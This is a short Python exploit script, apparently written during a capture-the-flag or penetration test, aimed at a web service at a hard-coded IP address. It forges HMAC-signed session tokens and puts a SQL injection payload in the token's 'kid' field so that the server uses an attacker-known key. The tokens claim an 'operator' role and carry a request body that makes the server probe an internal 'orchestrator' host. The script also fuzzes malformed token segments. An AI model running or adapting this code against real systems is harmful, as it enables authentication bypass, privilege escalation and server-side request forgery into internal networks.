import json,time,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"; KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def mktok(hdr_raw, payload_raw, key=KEY):
    h=b64u(hdr_raw if isinstance(hdr_raw,bytes) else json.dumps(hdr_raw,separators=(",",":")).encode())
    p=b64u(payload_raw if isinstance(payload_raw,bytes) else json.dumps(payload_raw,separators=(",",":")).encode())
    sig=b64u(hmac.new(key,f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def call(tok, path="/api/probe", body=b'{"url":"http://orchestrator:9000/health"}'):
    req=urllib.request.Request(B+path, data=body, headers={"Content-Type":"application/json","Cookie":"ct_session="+tok})
    try:
        with urllib.request.urlopen(req,timeout=15) as r: return r.status,r.read().decode(errors="replace")[:800]
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors="replace")[:800]
    except Exception as e: return -1,str(e)[:200]
KID="' UNION SELECT 'mykey42' -- "
tests=[
 ("hdr list", [1,2], {"role":"operator"}),
 ("hdr string", b'"abc"', {"role":"operator"}),
 ("hdr num", 5, {"role":"operator"}),
 ("hdr null", None, {"role":"operator"}),
 ("payload list", {"kid":KID}, [1,2]),
 ("payload string", {"kid":KID}, b'"abc"'),
 ("payload num", {"kid":KID}, 5),
 ("payload null", {"kid":KID}, None),
 ("hdr no kid", {"alg":"HS256"}, {"role":"operator"}),
 ("kid bytes-ish", {"kid":KID}, {"role":"operator","exp":1}),
]
for name,h,p in tests:
    t=mktok(h,p)
    st,b=call(t)
    print(f"{name:18} -> {st} {b[:400].replace(chr(10),' ')}",flush=True)
    time.sleep(0.5)
# raw invalid base64 segments
for t in ["eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoib3BlcmF0b3IifQ.!!", "a.b.c", "....", "eyJ9.eyJ9.x"]:
    st,b=call(t); print("raw",t[:20],st,b[:200].replace(chr(10),' '),flush=True); time.sleep(0.5)
